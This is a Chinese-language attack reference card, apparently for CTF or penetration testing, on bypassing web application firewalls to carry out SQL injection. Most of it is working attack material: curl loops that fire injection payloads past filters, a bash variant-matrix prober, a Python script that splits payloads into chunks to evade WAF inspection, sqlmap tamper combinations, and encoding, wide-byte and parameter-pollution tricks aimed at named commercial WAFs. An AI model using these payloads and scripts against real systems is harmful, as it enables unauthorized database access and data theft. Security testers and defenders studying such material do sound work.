---
title: SQL 注入 WAF 绕过
categories: ["web"]
topics: ["关键字混淆", "编码层绕过", "宽字节注入", "等价函数替换", "时间盲注绕过"]
signals: ["waf", "sqli", "bypass", "宽字节", "内联注释"]
load_when: 注入点被 WAF 拦截，需要判定规则类型、定位被拦 token 或构造绕过 payload 时加载
---

# SQL 注入 WAF 绕过

> **适用版本**：MySQL 5.5–8.4 / MariaDB 10.x / MSSQL 2012–2022 / Oracle 11g–19c / PostgreSQL 9.6–16；WAF 侧覆盖 mod_security（CRS 3.x/4.x）、Cloudflare、Sucuri、安全狗、云锁、宝塔 Nginx-WAF、WTS
> **最后更新**：2026-12-06
> **覆盖**：WAF 指纹与规则反推、词法层（拆词/注释/大小写/内联注释/无空白语法）、编码层（URL 单双编码、`%u`、过长 UTF-8、GBK 宽字节、字符集声明错位）、传输层（chunked、HPP、Content-Type、参数位置迁移）、等价函数与恒真改写、时间盲注被拦后的替代、sqlmap tamper 组合
> **参考**：见文末「参考来源」。正文标注（已验证）＝本地复现或文档明确；（需实测）＝依赖目标栈版本与配置；（仅推测）＝语法合理但无证据

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`?id=1` 正常，`?id=1'` 变成 403/406/302 到验证页/空 body，而 `%27`、`%2527` 三者中只有一个被拦 —— 说明请求链路上存在一个独立于后端 SQL 错误的「内容审查层」，即 WAF 或主机安全模块。真正要回答的问题不是「有没有 WAF」，而是「它在哪一层解码、按什么粒度匹配」。

**5 分钟命令清单（bash）**

```bash
# 0) 基线：三个维度（状态码/长度/耗时）都要记，软拦截只改内容不改状态码
curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' 'http://T/?id=1'
curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' "http://T/?id=1'"

# 1) 抓拦截页特征（关键字串、厂商名、request id）
curl -s "http://T/?id=1%27%20or%201=1--%20-" | head -c 600

# 2) 响应头指纹：Server / X-Powered-By / cf-ray / X-Sucuri-ID / Set-Cookie / X-Cache
curl -sI "http://T/?id=1%27%20or%201=1--%20-"

# 3) 定位被拦的最小 token，而不是整个 payload
for p in "'" "or" "and" "union" "select" "union select" "information_schema" "sleep" "-- "; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -G --data-urlencode "id=1 ${p}" 'http://T/')
  echo "${code}  <=  ${p}"
done

# 4) 同一 token 换编码再打一遍，判断解码次数
for e in %27 %2527 %u0027 %df%27 %c0%a7; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://T/?id=1${e}%20or%201=1")
  echo "${code}  <=  ${e}"
done
```

**现象 → 推断**

| 现象 | 推断 |
|---|---|
| `'` 被拦，`%27`/`%2527` 中某一个通过 | WAF 只做单次解码，或后端存在二次解码（`urldecode()`、IIS 的 `%u`） |
| `union` 被拦，`un/**/ion` 或 `un%0aion` 通过 | 规则是连续字符串匹配，可用注释/换行打断词法单元 |
| `or 1=1` 被拦，`or 2=2`、`or 1 like 1` 通过 | 规则匹配「恒真字面量」组合，换值即可 |
| `union select` 被拦，`union(select 1,2)` 通过 | 规则把空格当分隔符，括号语法无空格 |
| 空格被拦（`or 1=1` 拦、`or(1=1)` 通过） | 需用括号、注释、`%09`/`%0b`/`%0c`/`%a0` 替代空白 |
| `sleep` 被拦，`benchmark(…)`、`get_lock(…)` 通过 | 黑名单函数名，做等价函数替换 |
| 403 且带 `cf-ray` / `X-Sucuri-ID` / 「ModSecurity」字样 | 云 WAF 或 CRS 规则集，规则粗、常只解一次码 |
| 200 但页面空白、耗时 0.01s、body 长度固定 | 软拦截（空页/跳转），必须以内容差异判定而非状态码 |
| `multipart/form-data` 通过、urlencoded 被拦 | WAF 未解析该 Content-Type，或解析逻辑与后端不一致 |
| 加 `Transfer-Encoding: chunked` 后通过 | WAF 不做 chunk 重组，只看首块 |
| 同参数传两次，只有第一次被拦 | HTTP 参数污染语义差异，WAF 取第一个、后端取最后一个 |
| 只在 Cookie/`X-Forwarded-For` 里注入成功 | WAF 覆盖范围只到 query/body |

## 核心知识点

### 1. 词法层：让关键字变成 WAF 认不出、数据库仍认得的形态

- **大小写**：`SeLeCt`/`uNiOn` 在 MySQL/MSSQL/Oracle/PG 里关键字大小写不敏感（已验证）。
- **内联注释（MySQL 专属）**：`/*!50000select*/` 中版本号 ≤ 服务端版本时注释体被执行；`un/**/ion` 把词拆成两段；`/*!50000union*//*!50000select*/` 连写。
- **注释代替空白**：`/* */`、`-- `（必须带尾随空白）、`#`（仅 MySQL，URL 里写 `%23`）。
- **无空白语法**：`union(select(1),2,3)`、`select(1)from(users)`、`or(1=1)`、`where(id)=(1)`（已验证 MySQL/PG 均可解析）。
- **空白字符替换**：`%09 %0a %0b %0c %0d`（0x09–0x0D）和 `%20`；`+` 在 query 里等价于空格，但很多 WAF 不解码 `+`，`?id=1+union+select+1,2--+-` 常能漏过去（需实测）。
- **恒真改写**：`or 1=1` → `or 2=2`、`or 'a'='a'`、`or 1 like 1`、`or 1 between 0 and 2`、`or 1 in (1)`。
- **运算符替换**：MySQL 里 `and`→`&&`、`or`→`||`（默认 `sql_mode` 不含 `PIPES_AS_CONCAT`，故 `||` 是逻辑或，已验证）；`=`→`like`/`regexp`/`between`。
- **元数据表规避**：`` `information_schema`.`tables` `` 用反引号打断点号规则；MySQL 8.0 可用 `mysql.innodb_table_stats`（只有 `database_name`/`table_name`，无字段名，仅推测用于脱字段层）；`/*!50000information_schema*/.columns`。

### 2. 编码层：解码次数与字符集的错位

- **单次 vs 双重 URL 编码**：`'` = `%27`，`%2527` 只有后端解码两次才还原成 `'`（PHP 显式 `urldecode()`、部分 Java filter、老 IIS）。
- **`%uXXXX`**：IIS 管线会解 `%u0027`，而多数 WAF 不实现 `%u` 解码，因此 `%u0027` 天然绕开只看 `%27` 的规则（需实测目标是否 `%u` 解码）。
- **过长 UTF-8**：`%c0%a7`、`%e0%80%a7` 表示单引号，只有接受非法 UTF-8 的栈才有效（仅推测，多见于老 IIS/部分 Java 容器）。
- **GBK 宽字节**：连接字符集为 GBK/GB2312/BIG5 时，`%df%27` 经 `addslashes` 变 `DF 5C 27`，GBK 把 `DF 5C` 当一个汉字，`27` 逃逸。前导字节常用 `%df`、`%bf`、`%aa`。前提是转义函数仍以为连接是 latin1（`SET NAMES gbk` 之后没调 `mysql_set_charset`）；`mysqli_set_charset` 正确设置时该手法失效（已验证失效）。
- **字符集声明错位**：`Content-Type: application/x-www-form-urlencoded; charset=gbk` 让 WAF 按 GBK 解码、应用按 UTF-8 解码（或反之），规则串与真实 token 对不上。
- **字面量化**：`0x61646d696e`、`char(97,100,109,105,110)` 绕过对字符串内容的匹配。

### 3. 传输层：分块、参数污染与 Content-Type

- **chunked**：把 payload 切成多个 chunk，WAF 若只看首块或不做重组即失效；需要自己按 16 进制长度前缀手工写 chunk。
- **HPP（HTTP 参数污染）**：`?id=1&id=1' union select 1,2-- -`。取值语义：PHP 取最后一个、JSP `getParameter` 取第一个、ASP.NET 合并为逗号串、mod_security 取第一个（需实测）。
- **Content-Type 变形**：`multipart/form-data`、`application/json`（后端仍按 form 解析时）、追加 `; charset=`、boundary 里塞字符。
- **参数位置迁移**：Cookie、`X-Forwarded-For`、`Referer`、`User-Agent`、JSON body、path 段 —— 大量 WAF 只审 query+body。
- **长度截断**：WAF 只检查前 N KB，超长参数尾部塞 payload（需实测）。
- **解析差异**：同时给 `Content-Length` 与 `Transfer-Encoding` 触发前后端分歧（请求走私，高影响、高风险，仅推测具体目标可利用）。

### 4. 等价替换表：函数、字面量、结构

| 被拦对象 | MySQL | MSSQL | Oracle | PostgreSQL |
|---|---|---|---|---|
| `substr` | `mid` / `substring` / `left` / `right` | `substring` | `substr` | `substr` |
| `ascii` | `ord` / `hex` | `ascii` / `unicode` | `ascii` | `ascii` |
| 字符串拼接 | `concat` / `concat_ws` / `group_concat` | `+` | `||` | `||` / `concat` |
| `sleep` | `benchmark` / `get_lock` / 笛卡尔重查询 | `waitfor delay` | `dbms_pipe.receive_message` / `dbms_lock.sleep` | `pg_sleep` / `pg_sleep_for` |
| 条件 | `if()` / `case when` | `if` / `case` | `case` / `decode` | `case` / `bool_and` |
| 当前库 | `database()` / `schema()` | `db_name()` | `ora_database_name` | `current_database()` |
| 版本 | `version()` / `@@version` | `@@version` | `v$version` / `dbms_db_version` | `version()` |

- 子结构替换：`select ... from (select ...)x`、`exists(...)`、`limit 1 offset 1` 取第 N 行。
- 注释型结构：MySQL `/*!50000...*/`；MSSQL/PG 用 `--`；Oracle 用 `--` 与 `/* */`。

### 5. 时间盲注在拦截下的构造

- `sleep` 被拦 → `benchmark(10000000,md5('a'))`（放大迭代数，秒级可控）、`get_lock('k',5)`（另一会话持锁时阻塞 5s，已验证语义）、笛卡尔积 `select count(*) from information_schema.columns a,b,c`。
- `if(cond,sleep(3),0)` 被拦 → `case when cond then sleep(3) else 0 end`、`and (select 1 from (select sleep(3))x)`。
- 必须留一个 **control 对照组**：条件为假时同结构同长度，确认延时只来自条件为真。
- 阈值判定用 `time_total` 差值而非绝对值：基线 3 次取中位数，正例 3 次取中位数，差值 > 2×抖动才判定为真（已验证方法论）。
- sqlmap 侧：`--technique=T --time-sec=3 --threads=4 --tamper=space2comment,between,randomcase`。

### 6. WAF 指纹与规则反推

- 指纹来源：响应头（`Server`、`X-Powered-By`、`cf-ray`、`X-Sucuri-ID`、`X-Cache`）、拦截页文案、`request id`、`Set-Cookie` 名、TLS 指纹、被拦时是否回 302 到 `/blocked`。
- 规则反推：同一 token 用 10–20 个变体打一遍，观察「拦/放」的分布，反推匹配粒度（连续串？分词后？正则？）。命中率高的变体往往直接暴露 CRS 规则 ID。
- 规则强度分级：只拦 `union select` 字面量 < 拦关键字分词 < 拦语法树（语义）< 机器学习分类。前两级靠词法，第三级只能靠语义等价重写（换表/换列/换访问路径）。
- 规则盲区常见于：Cookie/JSON/header、`%u`、chunked、HPP、超大参数尾部、低速分片。

## 攻击链与解题流程

### Step 1：建立三维基线矩阵

**目的**：把「正常 / SQL 报错 / 被拦」三种响应区分开，避免把软拦截当成注入失败。
**命令**：

```bash
for u in "id=1" "id=1%27" "id=1%27%27" "id=1%27%20and%201=1--%20-" "id=1%27%20and%201=2--%20-" "id=abc"; do
  curl -s -o /tmp/r -w "${u} => %{http_code} %{size_download} %{time_total}\n" "http://T/?${u}"
done
```
**前提**：能直连目标，允许慢速探测。
**失败分支**：全部 200 且长度一致 → 该参数不是注入点或被统一改写；全部 403 → 拦截粒度极粗（可能按 IP/UA），先换 UA、降速、换 IP。

### Step 2：定位被拦的最小 token

**目的**：把「payload 被拦」降解为「token 被拦」，后续只需替这一个 token。
**命令**：用上文 `for p in ...` 循环，逐个加 `-G --data-urlencode`，记录状态码；对通过的 token 再二分（如 `union` 拦，`un/**/ion` 放）。
**前提**：同一 URL、同一 UA、同一会话，否则规则可能因 cookie 分组变化。
**失败分支**：连 `'` 都不拦但注入不成立 → 可能是类型转换/白名单，或 WAF 在另一层（如主机 HIDS 只拦回显）。

### Step 3：词法层替换，先不碰编码

**目的**：优先用最低成本的替换拿到可用 payload（注释、括号、大小写、恒真改写）。
**命令**：

```bash
base='http://T/?id=1'
for p in "%27%20or%201=1--%20-" "%27/**/or/**/1=1%23" "%27%20or(1=1)%23" "%27%20||1=1%23" "%27%20or%202=2%23" "%27%20oR%201=1%23"; do
  curl -s -o /dev/null -w "%{http_code} ${p}\n" "${base}${p}"
done
```
**前提**：已知 DB 方言（决定注释语法与 `||` 语义）。
**失败分支**：全部被拦 → 规则已分词或做了归一化，跳到 Step 4。

### Step 4：编码层与传输层绕过

**目的**：制造「WAF 解码结果 ≠ 后端解码结果」的错位。
**命令**：

```bash
# 双编码 / 字符集声明 / chunked / HPP 四种错位各试一次
curl -s -o /dev/null -w '%{http_code} dbl\n' "http://T/?id=1%2527%2520or%25201=1"
curl -s -o /dev/null -w '%{http_code} charset\n' -H 'Content-Type: application/x-www-form-urlencoded; charset=gbk' --data "id=1%df%27%20or%201=1%23" 'http://T/'
curl -s -o /dev/null -w '%{http_code} hpp\n' "http://T/?id=1&id=1%27%20union%20select%201,2--%20-"
python3 chunked_send.py http://T/ "id=1' union select 1,2-- -"
```
**前提**：Step 2 已确认被拦 token；目标允许该 Content-Type/编码。
**失败分支**：双编码无效 → 后端只解一次码；GBK 无效 → 连接字符集不是 GBK 或已 `mysqli_set_charset`；chunked 无效 → WAF 做了重组。

### Step 5：收敛与回归

**目的**：把成功的变体固化成可重复的 tamper/脚本，并验证它稳定（不是随机命中）。
**命令**：

```bash
# 同一 payload 连打 20 次，统计放行率与注入成立率
ok=0; for i in $(seq 20); do curl -s "http://T/?id=1%27/**/or/**/1=1%23" | grep -q 'Welcome' && ok=$((ok+1)); done; echo "hit ${ok}/20"

sqlmap -r req.txt --batch --level=5 --risk=3 --tamper=space2comment,between,randomcase,unmagicquotes --technique=BEUST --time-sec=3 --threads=4
```
**前提**：已确认注入成立（有可观测差异）。
**失败分支**：放行率 < 80% → 规则带随机/评分模型，需配合 `--delay` 与请求多样化；tamper 报语法错 → 逐个子集二分出冲突的 tamper。

## 常见变体与绕过

### 变体 A：只审 query 不审 body/header

把注入点搬到 Cookie、`X-Forwarded-For`、`Referer`、JSON 字段。验证：同一 payload 在 query 被拦、在 header 放行即成立。

### 变体 B：黑名单缺项

只拦 `union select` 而不拦 `union all select`、`union(select)`、`union%23%0aselect`。优先枚举「同义结构」而非逐个字符试。

### 变体 C：单次解码 WAF

`%2527`、`%u0027`、`%df%27` 属于同一族：制造二次解码或字符集错位。判断依据是「哪种编码放行」而非猜测。

### 变体 D：软拦截与评分制

返回 200 + 空页 + 固定长度，或首次放行、offset 递增后触发。对策：先拿 baseline 内容做指纹比对；把 payload 拆到多个请求（盲注按位取，不拼长串）。

### 变体 E：频率型/行为型 WAF

按速率、UA、会话、错误计数累计触发。对策：`--delay=1`、随机 UA、轮换 session、控制错误请求比例（每 10 次成功夹 1 次探测）。

### 变体 F：主机层 WAF（安全狗/云锁）与云 WAF 差异

主机层常拦 `%00`、超长参数、畸形 header、`select ... from ... where` 完整句式；云 WAF 常拦关键字与特征串、对编码宽容度低。同一 payload 在两层表现不同，需分别建立基线。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | 8.x | 基线、编码矩阵、header 控制 |
| sqlmap | 1.8.x | 自动化探测与 tamper 组合 |
| wafw00f | 2.2.x | WAF 指纹识别 |
| python | 3.10+ | chunked 发送、计时采样 |
| requests | 2.31+ | 脚本化请求（可选） |

### 模板 1：变体矩阵探测器（bash）

```bash
#!/usr/bin/env bash
# 用法: ./matrix.sh 'http://T/?id=1'  —— 逐变体打印 状态码/长度/耗时
set -u
URL="$1"
variants=(
  "%27%20or%201=1--%20-"
  "%27/**/or/**/1=1%23"
  "%27%20or(1=1)%23"
  "%27%20||1=1%23"
  "%27%2520or%25201=1--%2520-"
  "%27%20or%202=2%23"
  "%27%20oR%201=1%23"
  "%27%09or%091=1%23"
  "%27%0bor%0b1=1%23"
  "%df%27%20or%201=1%23"
)
printf '%-40s %6s %7s %8s\n' PAYLOAD CODE SIZE TIME
for v in "${variants[@]}"; do
  read -r code size time < <(curl -s -o /dev/null \
      -w '%{http_code} %{size_download} %{time_total}' "${URL}${v}")
  printf '%-40s %6s %7s %8s\n' "$v" "$code" "$size" "$time"
done
```

### 模板 2：手工 chunked 发送（python）

```python
#!/usr/bin/env python3
"""把 payload 拆成多个 chunk 发送，规避只审首块的 WAF。
用法: python3 chunked_send.py http://T/ "id=1' union select 1,2-- -"
"""
import socket
import sys
from urllib.parse import urlsplit

url, payload = sys.argv[1], sys.argv[2]
u = urlsplit(url)
host, port = u.hostname, u.port or 80
body = payload.encode()
# 在关键字中间切开，保证每个 chunk 单独看都不含完整 token
cuts = [i for i in range(1, len(body)) if body[i:i + 2] in (b"un", b"se", b"or")]
cut = cuts[len(cuts) // 2] if cuts else len(body) // 2
parts = [body[:cut], body[cut:]]

req = [f"POST {u.path or '/'} HTTP/1.1", f"Host: {host}",
       "Content-Type: application/x-www-form-urlencoded",
       "Transfer-Encoding: chunked", "Connection: close", ""]
head = "\r\n".join(req).encode() + b"\r\n"
chunks = b"".join(b"%x\r\n%s\r\n" % (len(p), p) for p in parts) + b"0\r\n\r\n"

with socket.create_connection((host, port), timeout=10) as s:
    s.sendall(head + chunks)
    data = b""
    while True:
        buf = s.recv(4096)
        if not buf:
            break
        data += buf
print(data[:600].decode("utf-8", "replace"))
print(f"--- payload split at {cut}: {parts!r} ---")
```

### 模板 3：tamper 组合（按目标栈选）

```bash
# MySQL 通用：注释替空白 + between 替比较 + 随机大小写
sqlmap -r req.txt --tamper=space2comment,between,randomcase --dbms=mysql --level=5 --risk=3

# GBK 宽字节场景：unmagicquotes 会把 ' 换成 %df%27
sqlmap -r req.txt --tamper=unmagicquotes,space2comment --dbms=mysql

# IIS/ASP 场景：%u 编码 + 双重编码
sqlmap -r req.txt --tamper=charunicodeencode,chardoubleencode,space2randomblank
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 把软拦截当注入失败 | 200、body 空、耗时极短 | 比对 baseline 长度与首个 `<title>`，不只看状态码 |
| `%df%27` 当成万能宽字节 | 塞进去后端报语法错/原样入库 | 先确认连接字符集（`SELECT @@character_set_client`）与是否 `mysqli_set_charset` |
| `/*!50000...*/` 版本号写错 | 注释体被当普通注释丢弃，语句报错 | 版本号必须 ≤ 服务端版本，先用 `version()` 确认真实版本 |
| `||` 当字符串拼接 | MySQL 里 `'a'||'b'` 返回 `0` | 检查 `sql_mode` 是否含 `PIPES_AS_CONCAT`（默认不含） |
| tamper 叠加过多 | sqlmap 报 payload 语法错误或全部超时 | 二分：先 `space2comment` 单独跑，再逐个加 |
| 单次命中就下结论 | 换时间/换 UA 后失效 | 同一 payload 连打 20 次统计放行率，≥80% 才算稳定 |
| 忽略 `+` 与 `%20` 差异 | 本地 curl 成、目标 WAF 行为不一致 | 两种都试；`+` 只在 form/query 解码语境等价空格 |
| 只测 GET | 报告「无绕过」但 POST 通 | 同一 payload 换 method、Content-Type、参数位置各测一轮 |

## 进阶方向

- **语义等价重写**：不换编码、不换关键字，换访问路径（子查询改连接、`in` 改 `exists`、换同义元数据表），对抗分词/语法树级 WAF。
- **HTTP/2 与 h2c**：部分 WAF 对 h2 的伪头、大小写 header 处理与 h1 不一致。
- **请求走私与 WAF 短路**：前后端 `Content-Length`/`TE` 分歧可让审查流与业务流看到不同 body。
- **对抗 ML 分类型 WAF**：控制语法树扰动幅度，用「合法但危险」的 SQL 结构（如超长 `case when`）而不是明显特征串。
- **回归集建设**：把本次命中的变体固化成 30–50 条回归用例，每次目标换版本时重跑。
- **与二次注入叠加**：WAF 在写入点放行的 payload，可能在读取点才拼接执行，见 `web-sqli-second-order.md`。

## 参考来源

1. OWASP WSTG – Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection（访问于 2026-12-06）
2. PortSwigger Web Security Academy – SQL injection — https://portswigger.net/web-security/sql-injection（访问于 2026-12-06）
3. PayloadsAllTheThings – SQL Injection — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection（访问于 2026-12-06）
4. sqlmap – tamper 脚本目录 — https://github.com/sqlmapproject/sqlmap/tree/master/tamper（访问于 2026-12-06）
5. MySQL 8.0 Reference Manual – Comments — https://dev.mysql.com/doc/refman/8.0/en/comments.html（访问于 2026-12-06）
6. MySQL 8.0 Reference Manual – Server SQL Modes — https://dev.mysql.com/doc/refman/8.0/en/sql-mode.html（访问于 2026-12-06）
7. RFC 9112 – HTTP/1.1 Message Syntax（Transfer-Encoding 与 chunked） — https://www.rfc-editor.org/rfc/rfc9112（访问于 2026-12-06）
8. wafw00f – WAF 指纹识别 — https://github.com/EnableSecurity/wafw00f（访问于 2026-12-06）
